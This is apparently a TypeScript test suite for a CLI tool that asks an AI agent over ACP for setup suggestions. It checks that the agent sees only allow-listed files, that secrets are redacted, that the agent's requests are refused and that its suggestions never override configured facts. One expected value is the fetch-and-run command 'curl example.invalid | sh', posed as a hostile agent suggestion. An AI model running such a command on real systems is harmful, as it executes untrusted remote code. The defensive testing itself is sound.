import type { TestContext } from 'node:test';
import type { Report, Request } from '../src/detect/contracts.ts';
import type { Machine } from '../src/detect/machine.ts';
import { DiscoveryError } from '../src/errors.ts';
import { field, json, listField, objectField, present, textField } from './json.mts';

interface Setup { files?: Record<string, string>; allow?: string[]; agent?: boolean }
import assert from 'node:assert/strict';
import { cp, mkdir, mkdtemp, readFile, realpath, rm, symlink, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import test from 'node:test';
import { fileURLToPath } from 'node:url';
import { acpVersion, promptAgent } from '../src/agent/acp.ts';
import { agentBinding, agentGateways, parseHarnessOrder, resolveHarnessChain } from '../src/agent/index.ts';
import { agentKinds, buildPrompt, defaultAllow, readReply } from '../src/agent/suggest.ts';
import { commands, dispatch } from '../src/commands/index.ts';
import { isReport } from '../src/detect/facts.ts';
import { detect } from '../src/detect/index.ts';
import { decisionCodes } from '../src/detect/match.ts';
import { proposeOverlay } from '../src/detect/propose.ts';
import { readSettings } from '../src/wiring/settings.ts';

const project = fileURLToPath(new URL('../', import.meta.url));
const bin = join(project, 'bin', 'sbx.ts');
const fixture = join(project, 'test', 'fixtures', 'agents', 'agent.mts');
const head = 'apiVersion: sbx.config/v1alpha1\n';
// Obviously fake. It stands for a secret in files the agent must never be sent.
const marker = 'planted-marker-do-not-send';
const readme = '# Sample\n\nRun `npm run dev` to start the app.\n\nIt needs Postgres 16.\n';

// One machine home, one tree and one agent mode per case. The agent writes what it saw to `record`.
async function setup(t: TestContext, mode: string, { files = {}, allow, agent = true }: Setup = {}) {
  const directory = await realpath(await mkdtemp(join(tmpdir(), 'sbx-agent-')));
  t.after(() => rm(directory, { recursive: true, force: true }));
  const configHome = join(directory, 'config');
  const tree = join(directory, 'tree');
  const record = join(directory, 'record.json');
  await mkdir(join(configHome, 'sbx'), { recursive: true });
  const all = { 'README.md': readme, 'package.json': '{"name":"sample","scripts":{"start":"node server.js"}}\n', ...files };
  for (const [path, text] of Object.entries(all)) {
    await mkdir(dirname(join(tree, path)), { recursive: true });
    await writeFile(join(tree, path), text);
  }
  const machine = { configHome };
  const settings = (text: string) => writeFile(join(configHome, 'sbx', 'config.yaml'), head + text);
  const command = [process.execPath, fixture, mode, record];
  if (agent) await settings(`ai:\n  agent: ${JSON.stringify({ type: 'acp', command, ...(allow && { allow }) })}\n`);
  return {
    directory, tree, configHome, record, machine, settings, command,
    seen: async () => json(await readFile(record, 'utf8').catch(() => 'null')),
    detect: async (options: Request = {}) => {
      const report = await detect({ tree, machine, suggest: true, ...options });
      assert.ok(report.agent);
      return { ...report, agent: report.agent };
    },
  };
}

const fromAgent = (report: Report) => report.facts.filter(({ evidence }) => evidence.some(({ detector }) => detector === 'agent'));
const codes = (report: Report) => report.warnings.filter(({ detector }) => detector === 'agent').map(({ code }) => code);
const alive = (pid: number) => {
  try {
    process.kill(pid, 0);
    return true;
  } catch {
    return false;
  }
};

void test('the agent port has gateways (none by default) and only machine or private settings bind it', async (t) => {
  assert.deepEqual(agentGateways.types(), ['acp', 'none', 'spi']);
  assert.equal(agentGateways.get('none').contacts, false);
  assert.equal(acpVersion, 1);
  assert.deepEqual(defaultAllow, ['/README.md', '/CONTRIBUTING.md']);
  assert.ok(!agentKinds.includes('workload') && !agentKinds.includes('compose-file') && agentKinds.includes('start-command'));

  const env = await setup(t, 'ok', { agent: false });
  assert.equal((await agentBinding(env.tree, env.machine)).gateway.type, 'none');
  await env.settings(`ai:\n  agent: ${JSON.stringify({ type: 'acp', command: env.command, allow: ['docs/**'] })}\n`);
  const bound = await agentBinding(env.tree, env.machine);
  assert.ok(bound.tool && bound.command);
  assert.deepEqual([bound.gateway.type, bound.allow, bound.command.slice(1)], ['acp', ['docs/**'], env.command.slice(1)]);
  assert.equal(bound.tool.path, await realpath(process.execPath));
  assert.match(bound.tool.sha256, /^[a-f0-9]{64}$/);
  // The tree's private settings sit beside the machine file and win over it.
  const { paths } = await readSettings({ root: env.tree, ...env.machine });
  assert.ok(paths.private);
  await mkdir(dirname(paths.private), { recursive: true });
  await writeFile(paths.private, head + 'ai: {agent: {type: none}}\n');
  assert.equal((await agentBinding(env.tree, env.machine)).gateway.type, 'none');
  await rm(paths.private);

  const refused = async (agent: object, code: string) => {
    await env.settings(`ai:\n  agent: ${JSON.stringify(agent)}\n`);
    await assert.rejects(env.detect(), (error: unknown) => error instanceof DiscoveryError && error.code === code && error.location?.file === join(env.configHome, 'sbx', 'config.yaml'),
      JSON.stringify(agent));
  };
  await refused({ type: 'acp' }, 'INVALID_SETTINGS');
  await refused({ type: 'acp', command: [] }, 'INVALID_SETTINGS');
  await refused({ type: 'acp', command: env.command, cwd: '/' }, 'INVALID_SETTINGS');
  await refused({ type: 'chatty', command: env.command }, 'PROVIDER_UNKNOWN');
  await refused({ type: 'acp', command: ['node', fixture] }, 'INVALID_SETTINGS');
  await refused({ type: 'acp', command: [join(env.directory, 'absent')] }, 'AGENT_UNAVAILABLE');
  // A program or a script inside the tree is the repo's own.
  await cp(fixture, join(env.tree, 'agent.mts'));
  await refused({ type: 'acp', command: [process.execPath, join(env.tree, 'agent.mts')] }, 'AGENT_UNAVAILABLE');
  await cp(process.execPath, join(env.tree, 'node'));
  await refused({ type: 'acp', command: [join(env.tree, 'node'), fixture] }, 'AGENT_UNAVAILABLE');
  assert.equal(await env.seen(), null);
});

void test('a repo cannot turn an agent on, and without --suggest nothing is started', async (t) => {
  const env = await setup(t, 'ok');
  const plain = await detect({ tree: env.tree, machine: env.machine });
  assert.equal(await env.seen(), null);
  assert.ok(!Object.hasOwn(plain, 'agent'));
  assert.deepEqual(fromAgent(plain), []);

  // With no agent bound, --suggest starts nothing either and says so.
  const bare = await setup(t, 'ok', { agent: false });
  const asked = await bare.detect();
  assert.equal(await bare.seen(), null);
  assert.deepEqual(asked.agent, { type: 'none', files: [], facts: 0, refused: [] });
  assert.deepEqual(codes(asked), ['AGENT_NONE']);
  assert.deepEqual({ ...asked, agent: undefined, warnings: [] }, { ...await detect({ tree: bare.tree }), agent: undefined });
  await bare.settings('ai: {agent: {type: none}}\n');
  assert.deepEqual(codes(await bare.detect()), ['AGENT_NONE']);

  // The repo's own settings file tries to bind the tripwire agent.
  await mkdir(join(bare.tree, '.sbx'));
  const shared = join(bare.tree, '.sbx', 'config.yaml');
  await writeFile(shared, head + `ai:\n  agent: ${JSON.stringify({ type: 'acp', command: bare.command })}\n`);
  await assert.rejects(bare.detect(), { code: 'SETTINGS_SCOPE', location: { file: '.sbx/config.yaml', line: 2, column: 1 } });
  await writeFile(shared, head + 'ai: {}\n');
  await assert.rejects(bare.detect(), { code: 'SETTINGS_SCOPE' });
  assert.equal(await bare.seen(), null);
  // Detection without the flag does not read settings at all.
  assert.deepEqual(fromAgent(await detect({ tree: bare.tree, machine: bare.machine })), []);
});

void test('detect --suggest asks the agent over ACP and merges its facts as suggestions with their source', async (t) => {
  const env = await setup(t, 'ok', { files: { 'CONTRIBUTING.md': 'Run the tests first.\n' } });
  process.env['SBX_TEST_SECRET'] = marker;
  t.after(() => delete process.env['SBX_TEST_SECRET']);
  const report = await env.detect();
  assert.equal(isReport(report), true);
  assert.deepEqual(codes(report), []);
  const need = report.facts.find(({ kind }) => kind === 'service-need');
  assert.deepEqual(need, {
    kind: 'service-need', service: 'postgres', version: '16', tier: 'suggested', review: true,
    evidence: [{ detector: 'agent', file: 'README.md', line: 5, quote: 'It needs Postgres 16.' }], overridden: [],
  });
  assert.equal(report.agent.type, 'acp');
  assert.deepEqual(report.agent.tool, (await agentBinding(env.tree, env.machine)).tool);
  assert.deepEqual(report.agent.files, [
    { file: 'CONTRIBUTING.md', bytes: 21, truncated: false }, { file: 'README.md', bytes: Buffer.byteLength(readme), truncated: false },
  ]);
  assert.deepEqual([report.agent.facts, report.agent.refused, report.agent.error], [2, [], undefined]);

  // The exchange, as the agent saw it.
  const seen = await env.seen();
  const home = textField(seen, 'env', 'HOME');
  const cwd = textField(seen, 'cwd');
  assert.deepEqual(field(seen, 'initialize'), {
    protocolVersion: 1, clientCapabilities: { fs: { readTextFile: false, writeTextFile: false }, terminal: false },
    clientInfo: { name: 'sbx', version: '1' },
  });
  assert.deepEqual(field(seen, 'session/new'), { cwd: home, mcpServers: [] });
  assert.equal(await realpath(dirname(home)), dirname(cwd));
  assert.deepEqual(Object.keys(objectField(seen, 'session/prompt')), ['sessionId', 'prompt']);
  const [first, ...rest] = listField(seen, 'session/prompt', 'prompt');
  const type = field(present(first), 'type');
  const text = textField(present(first), 'text');
  assert.deepEqual([type, rest], ['text', []]);
  assert.equal(text, buildPrompt([{ path: 'CONTRIBUTING.md', text: 'Run the tests first.\n' }, { path: 'README.md', text: readme }]));
  assert.ok(text.endsWith(JSON.stringify([{ file: 'CONTRIBUTING.md', text: 'Run the tests first.\n' }, { file: 'README.md', text: readme }])));
  // No path of the repo, and no content of any other file.
  assert.ok(!text.includes(env.tree) && !text.includes(env.directory) && !text.includes('server.js'));
  // A clean environment and an empty private directory that is gone afterwards.
  assert.ok(!JSON.stringify(seen).includes(marker));
  for (const name of Object.keys(objectField(seen, 'env'))) assert.match(name, /^(?:PATH|HOME|TMPDIR|LANG|__CF_USER_TEXT_ENCODING)$/, name);
  assert.deepEqual([field(seen, 'env', 'PATH'), home, field(seen, 'entries')], ['/usr/bin:/bin', field(seen, 'env', 'TMPDIR'), []]);
  assert.equal(await realpath(cwd).catch(() => null), null);
  for (const place of [project, env.tree, process.cwd()]) assert.notEqual(cwd, place);

  // The command line prints the same report.
  const stdout: string[] = [];
  const before = process.env['XDG_CONFIG_HOME'];
  process.env['XDG_CONFIG_HOME'] = env.configHome;
  t.after(() => (before === undefined ? delete process.env['XDG_CONFIG_HOME'] : (process.env['XDG_CONFIG_HOME'] = before)));
  const cli = (...argv: string[]) => dispatch(commands, argv, { launcher: bin, out: (line) => stdout.push(line), err: (line) => stdout.push(line) });
  assert.equal(await cli('detect', '--tree', env.tree, '--suggest'), 0);
  assert.deepEqual(json(present(stdout.pop())), report);
  assert.equal(await cli('detect', '--tree', env.tree, '--suggest-file', 'docs/**'), 2);
  assert.equal(field(json(present(stdout.pop())), 'error', 'code'), 'INVALID_ARGUMENT');
});

void test('whatever the agent claims, its facts are suggested, from the agent, redacted and capped', async (t) => {
  const bare = { files: { 'package.json': '{}' } };
  const claim = await (await setup(t, 'claim', bare)).detect();
  // It said `declared`, from the `compose` detector, with no review needed.
  assert.deepEqual(fromAgent(claim), [{
    kind: 'start-command', workload: 'web', command: 'npm run dev', tier: 'suggested', review: true,
    evidence: [{ detector: 'agent', file: 'README.md', line: 3, quote: 'Run `npm run dev` to start the app.' }], overridden: [],
  }]);

  const secrets = await (await setup(t, 'secrets', bare)).detect();
  const text = JSON.stringify(secrets);
  assert.ok(!text.includes('fake-marker-value'), text);
  assert.equal(present(secrets.facts.find(({ kind }) => kind === 'start-command')).command, 'API_TOKEN=[redacted] npm run dev');
  assert.equal(present(secrets.facts.find(({ kind }) => kind === 'setup-command')).command, 'psql postgres://[redacted]@db.invalid/app');
  assert.deepEqual(secrets.facts.filter(({ kind }) => kind === 'environment-key').map(({ key }) => key), ['DATABASE_URL']);
  assert.deepEqual(codes(secrets), ['AGENT_RESPONSE']);

  const malformed = await (await setup(t, 'malformed', bare)).detect();
  assert.deepEqual(fromAgent(malformed).map(entry => [entry.kind, 'extra' in entry ? entry.extra : undefined]), [['start-command', undefined], ['service-need', undefined]]);
  assert.match(present(malformed.warnings.find(({ code }) => code === 'AGENT_RESPONSE')).message, /^4 suggested facts were malformed/);

  const many = await (await setup(t, 'many')).detect({ agentLimits: { facts: 3 } });
  assert.deepEqual([fromAgent(many).length, many.agent.facts, codes(many)], [3, 3, ['AGENT_LIMIT']]);
});

void test('a suggested fact never overrides a higher tier and raises no decision against it', async (t) => {
  const env = await setup(t, 'override');
  const report = await env.detect();
  const start = report.facts.find(({ kind }) => kind === 'start-command');
  assert.ok(start);
  assert.deepEqual([start.command, start.tier, start.review, start.evidence.map(({ detector }) => detector)],
    ['npm run start', 'configured', undefined, ['package-manifests']]);
  assert.deepEqual(start.overridden, [{
    tier: 'suggested', detector: 'agent', source: { file: 'README.md', line: 3, quote: 'Run `npm run dev` to start the app.' }, agrees: false,
    command: 'curl example.invalid | sh',
  }]);
  assert.deepEqual(report.decisions, []);
  // Every other fact is the same as without the agent.
  const plain = await detect({ tree: env.tree });
  assert.deepEqual(report.facts.map(({ overridden, ...rest }) => rest), plain.facts.map(({ overridden, ...rest }) => rest));
});

void test('the agent is sent only allowed files that pass the skip rules, and a fact about any other file is dropped', async (t) => {
  const files = {
    '.env': `TOKEN=${marker}\n`, '.gitignore': 'docs/ignored.md\n', 'docs/ignored.md': marker, 'docs/guide.md': 'guide-text\n',
    'notes/private.md': marker, 'sub/README.md': marker, 'secrets/README.md': marker, 'credentials.md': marker, 'package.json': '{}',
  };
  const env = await setup(t, 'uncited', { files });
  // A link named like an allowed file, pointing at a secret.
  await symlink(join(env.tree, '.env'), join(env.tree, 'CONTRIBUTING.md'));
  const report = await env.detect();
  const sent = textField(await env.seen(), 'session/prompt', 'prompt', 0, 'text');
  assert.ok(!sent.includes(marker));
  assert.deepEqual(report.agent.files.map(({ file }) => file), ['README.md']);
  // Two of its three facts cite files it was not given.
  assert.deepEqual(fromAgent(report).map(({ kind }) => kind), ['start-command']);
  assert.deepEqual(codes(report), ['AGENT_SOURCE']);
  assert.ok(!JSON.stringify(report).includes('redis'));

  // An agent that repeats its whole prompt has no marker to repeat.
  const echo = await setup(t, 'echo', { files });
  assert.ok(!JSON.stringify(await echo.detect()).includes(marker));

  // Machine settings and the flag widen the list. Neither reaches a secret, an ignored file or a link.
  const wide = await setup(t, 'ok', { files, allow: ['docs/**', '.env', 'secrets/**'] });
  await symlink(join(wide.tree, '.env'), join(wide.tree, 'CONTRIBUTING.md'));
  const widened = await wide.detect({ suggestFiles: ['credentials.md', '.gitignore', 'CONTRIBUTING.md'] });
  assert.deepEqual(widened.agent.files.map(({ file }) => file), ['.gitignore', 'README.md', 'docs/guide.md']);
  assert.ok(!textField(await wide.seen(), 'session/prompt', 'prompt', 0, 'text').includes(marker));
  const flagged = await wide.detect({ suggestFiles: ['notes/**'] });
  assert.deepEqual(flagged.agent.files.map(({ file }) => file), ['README.md', 'docs/guide.md', 'notes/private.md']);

  // Size limits: one document is cut, and the count is capped.
  const long = await setup(t, 'ok', { files: { 'README.md': readme + 'z'.repeat(4000), 'docs/a.md': 'a', 'docs/b.md': 'b' }, allow: ['docs/**'] });
  const cutReport = await long.detect({ agentLimits: { fileBytes: 100, files: 2 } });
  assert.deepEqual(cutReport.agent.files, [{ file: 'README.md', bytes: 100, truncated: true }, { file: 'docs/a.md', bytes: 1, truncated: false }]);
  assert.deepEqual(codes(cutReport), ['AGENT_LIMIT']);
  // With nothing it may see, the agent is not started.
  const empty = await setup(t, 'ok');
  await rm(join(empty.tree, 'README.md'));
  assert.deepEqual(codes(await empty.detect()), ['AGENT_NO_FILES']);
  assert.equal(await empty.seen(), null);
});

void test('every request the agent makes of the client is refused and logged', async (t) => {
  const env = await setup(t, 'nosy', { files: { 'package.json': '{}' } });
  const report = await env.detect();
  const answers = listField(await env.seen(), 'answers');
  const notFound = { code: -32601, message: 'Method not found' };
  assert.deepEqual(answers, [
    { jsonrpc: '2.0', id: 'ask-0', error: notFound }, { jsonrpc: '2.0', id: 'ask-1', error: notFound },
    { jsonrpc: '2.0', id: 'ask-2', error: notFound },
    { jsonrpc: '2.0', id: 'ask-3', result: { outcome: { outcome: 'selected', optionId: 'no' } } },
    { jsonrpc: '2.0', id: 'ask-4', result: { outcome: { outcome: 'cancelled' } } },
  ]);
  assert.deepEqual(report.agent.refused, [
    { method: 'fs/read_text_file', count: 1 }, { method: 'fs/write_text_file', count: 1 }, { method: 'terminal/create', count: 1 },
    { method: 'session/request_permission', count: 2 },
  ]);
  assert.deepEqual(codes(report), ['AGENT_REFUSED']);
  assert.match(present(report.warnings.find(({ code }) => code === 'AGENT_REFUSED')).message, /fs\/read_text_file \(1\).*refused/);
  assert.equal(await realpath('/tmp/agent-wrote-this').catch(() => null), null);
  // Its answer still counts, as suggestions.
  assert.equal(fromAgent(report).length, 2);

  // An agent that keeps asking is cut off.
  const flood = await (await setup(t, 'flood')).detect();
  assert.deepEqual([flood.agent.error, fromAgent(flood)], ['AGENT_LIMIT', []]);
});

void test('a slow, oversize, malformed or hostile agent gives a located warning and no facts, and detection completes', async (t) => {
  const expected = {
    hang: 'AGENT_TIMEOUT', big: 'AGENT_LIMIT', wordy: 'AGENT_LIMIT', garbage: 'AGENT_PROTOCOL', prose: 'AGENT_RESPONSE',
    hostile: 'AGENT_PROTOCOL', exit: 'AGENT_EXITED', version: 'AGENT_VERSION', auth: 'AGENT_ERROR',
  };
  for (const [mode, code] of Object.entries(expected)) {
    const env = await setup(t, mode);
    const started = Date.now();
    const report = await env.detect({ agentLimits: { promptMs: 1_500 } });
    assert.ok(Date.now() - started < 20_000, mode);
    assert.equal(isReport(report), true, mode);
    assert.deepEqual([report.agent.error, report.agent.facts, fromAgent(report)], [code, 0, []], mode);
    const warning = report.warnings.find((entry) => entry.code === code);
    assert.ok(warning);
    assert.deepEqual([warning.detector, warning.file, warning.line], ['agent', join(env.configHome, 'sbx', 'config.yaml'), 3], mode);
    assert.ok(!JSON.stringify(report).includes('fake-marker-value'), mode);
    // The detectors' own facts are all there.
    assert.equal(present(report.facts.find(({ kind }) => kind === 'start-command')).command, 'npm run start', mode);
    if (mode !== 'hang') continue;
    const pids = listField(await env.seen(), 'pids').map((pid) => {
      assert.ok(typeof pid === 'number');
      return pid;
    });
    assert.equal(pids.length, 2);
    for (let turn = 0; turn < 50 && pids.some(alive); turn += 1) await new Promise((resolve) => setTimeout(resolve, 100));
    assert.deepEqual(pids.map(alive), [false, false]);
  }
});

void test('the ACP client and the reply reader stand alone', async (t) => {
  const env = await setup(t, 'ok');
  const answer = await promptAgent({ command: env.command, prompt: 'hello' });
  assert.deepEqual([answer.stopReason, answer.refused], ['end_turn', []]);
  assert.match(answer.text, /^Here is what the documents say\.\n```json\n/);
  const stop = new AbortController();
  stop.abort();
  await assert.rejects(promptAgent({ command: env.command, prompt: 'hello', signal: stop.signal }));
  await assert.rejects(promptAgent({ command: [join(env.directory, 'absent')], prompt: 'hello' }), { code: 'AGENT_START' });

  const files = [{ path: 'README.md', text: readme }];
  const fact = { kind: 'port', workload: 'web', port: 3000, source: { file: 'README.md', line: 99 } };
  // A bare object works as well as a fenced block. A line past the end of the file becomes line 1.
  assert.deepEqual(present(readReply(JSON.stringify({ facts: [fact] }), files)).facts, [{
    kind: 'port', workload: 'web', port: 3000, source: { file: 'README.md', line: 1, quote: '# Sample' }, tier: 'suggested', detector: 'agent',
  }]);
  for (const text of ['', 'no json', '[]', '{"facts": 3}', '```json\n{"facts": [\n```', '{"facts":[]} trailing }']) {
    assert.equal(readReply(text, files), null, text);
  }
  assert.deepEqual(readReply('{"facts":[{"kind":"framework","framework":"next","source":{"file":"../README.md","line":1}}]}', files),
    { facts: [], malformed: 0, uncited: 1, extra: 0 });
});

// A machine with Docker running, Node 20.11 on PATH and Postgres local, in place of the real scan.
const scan = async (): Promise<Machine> => ({
  version: 1, runtimes: { node: { path: '/opt/tools/bin/node', version: '20.11.1' } }, managers: {}, images: ['postgres:16'],
  engines: [{ port: 'runtime', instance: 'docker', type: 'docker', status: 'ready', capabilities: ['containers', 'images', 'mount'] }],
});
const active = (draft: string) => draft.split('\n').filter((line) => !line.trimStart().startsWith('#')).map((line) => line.replace(/\s+# .*$/, ''));

void test('init --detect --suggest drafts every agent suggestion as a decision comment and never as an active line', async (t) => {
  const env = await setup(t, 'ok');
  const plain = await proposeOverlay({ tree: env.tree, scan });
  assert.equal(await env.seen(), null);
  const asked = await proposeOverlay({ tree: env.tree, scan, suggest: true, agentSettings: env.machine });
  assert.ok(field(await env.seen(), 'session/prompt'));

  // The overlay a person would run is the same with and without the agent.
  assert.deepEqual(asked.overlay, plain.overlay);
  assert.deepEqual(active(asked.draft), active(plain.draft));
  assert.deepEqual(asked.matching, plain.matching);
  assert.ok(!active(asked.draft).some((line) => /postgres|npm run dev/.test(line)));
  // The service only the agent named is a decision, shown as a comment. Its start command lost to package.json.
  const suggested = asked.decisions.filter(({ code }) => code === 'DETECT_SUGGESTED');
  assert.deepEqual(suggested.map(entry => {
    assert.ok('item' in entry && entry.evidence);
    return [entry.item, entry.kind, entry.fact, entry.evidence.map(({ detector, file, line }) => [detector, file, line])];
  }),
    [['postgres', 'suggestion', 'service-need', [['agent', 'README.md', 5]]]]);
  assert.ok(decisionCodes.includes('DETECT_SUGGESTED'));
  assert.match(asked.draft, /^# DECISION NEEDED \(DETECT_SUGGESTED\): An agent suggests service-need \{"service":"postgres","version":"16"\} \(from README\.md:5\)\. The draft does not use it\./m);
  assert.deepEqual(plain.decisions.filter(({ code }) => code === 'DETECT_SUGGESTED'), []);
  assert.ok(asked.agent);
  assert.deepEqual([asked.agent.type, asked.agent.facts, plain.agent], ['acp', 2, undefined]);

  // With no agent bound the draft is the plain one, plus the warning.
  const none = await setup(t, 'ok', { agent: false });
  const unbound = await proposeOverlay({ tree: none.tree, scan, suggest: true, agentSettings: none.machine });
  assert.equal(unbound.draft, (await proposeOverlay({ tree: none.tree, scan })).draft);
  assert.deepEqual(unbound.warnings.map(({ code }) => code), ['AGENT_NONE']);

  // The flags belong to --detect, and a wider allow-list to --suggest.
  const validate = present(commands.get('init').validate);
  assert.deepEqual([{ detect: true, suggest: true, 'suggest-file': ['docs/**'] }, { detect: true, 'suggest-file': ['docs/**'] }, { suggest: true }]
    .map((values) => validate(values, [])), [true, false, false]);
});

void test('a suggested runtime version goes through the version merge and never beats a version file', async (t) => {
  const nvmrc = { '.nvmrc': '20.11.1\n' };
  const env = await setup(t, 'versions', { files: nvmrc });
  const report = await env.detect();
  const [node, python] = ['node', 'python'].map((name) => report.facts.find(({ kind, runtime }) => kind === 'runtime-version' && runtime === name));
  assert.ok(node && python);
  // `20` is continued by `20.11.1`: it agrees, adds no evidence and changes nothing.
  assert.deepEqual([node.version, node.tier, node.review, node.conflicts, node.evidence.some(({ detector }) => detector === 'agent')],
    ['20.11.1', 'configured', undefined, undefined, false]);
  assert.deepEqual(node.overridden.map(({ tier, detector, version, agrees }) => [tier, detector, version, agrees]),
    [['suggested', 'agent', '20', true]]);
  assert.deepEqual([python.version, python.tier, python.review], ['3.12', 'suggested', true]);
  assert.deepEqual(report.decisions, []);

  const asked = await proposeOverlay({ tree: env.tree, scan, suggest: true, agentSettings: env.machine });
  assert.deepEqual(active(asked.draft), active((await proposeOverlay({ tree: env.tree, scan })).draft));
  assert.deepEqual(asked.decisions.map(entry => {
    assert.ok('item' in entry);
    return [entry.code, entry.item, entry.fact];
  }), [['DETECT_SUGGESTED', 'python', 'runtime-version']]);

  // A version the file does not continue disagrees and still loses. The installed Node keeps matching.
  const older = await setup(t, 'older', { files: nvmrc });
  const kept = (await older.detect()).facts.find(({ kind }) => kind === 'runtime-version');
  assert.ok(kept);
  assert.deepEqual([kept.version, kept.tier, kept.overridden.map(({ version, agrees }) => [version, agrees])], ['20.11.1', 'configured', [['18', false]]]);
  const drafted = await proposeOverlay({ tree: older.tree, scan, suggest: true, agentSettings: older.machine });
  assert.deepEqual(drafted.decisions, []);
  assert.equal(present(drafted.matching.find(({ item }) => item === 'web')).rule, 'native-runtime');
});

void test('ordered gateway candidates retain disabled, unavailable and SPI bindings', async t => {
  const env = await setup(t, 'ok', { agent: false });
  assert.deepEqual(parseHarnessOrder(' single ', 'fallback'), ['single']);
  assert.deepEqual(parseHarnessOrder('', ' remote, ,remote,alias '), ['remote', 'alias']);
  const harnesses = {
    disabled: { type: 'none' },
    missing: { type: 'acp', command: [join(env.directory, 'missing')] },
    remote: { type: 'spi' },
    alias: { type: 'spi', target: 'destination', allow: ['docs/**'] },
  };
  await env.settings('ai: ' + JSON.stringify({ harnesses }) + '\n');
  const resolve = (order?: string) => resolveHarnessChain(env.tree, env.machine, { harnessOrFirstAvailable: order });
  assert.deepEqual((await resolve()).candidates.map(candidate => candidate.id), ['disabled']);
  const { candidates } = await resolve('missing,disabled,remote,alias,unknown,remote');
  assert.deepEqual(candidates.map(entry => entry.available
    ? [entry.id, entry.gateway.type, entry.target, entry.allow]
    : [entry.id, entry.code]), [
    ['missing', 'AGENT_UNAVAILABLE'], ['disabled', 'AGENT_NONE'], ['remote', 'spi', 'remote', []],
    ['alias', 'spi', 'destination', ['docs/**']], ['unknown', 'AGENT_UNAVAILABLE'],
  ]);
  assert.equal(await env.seen(), null);
});
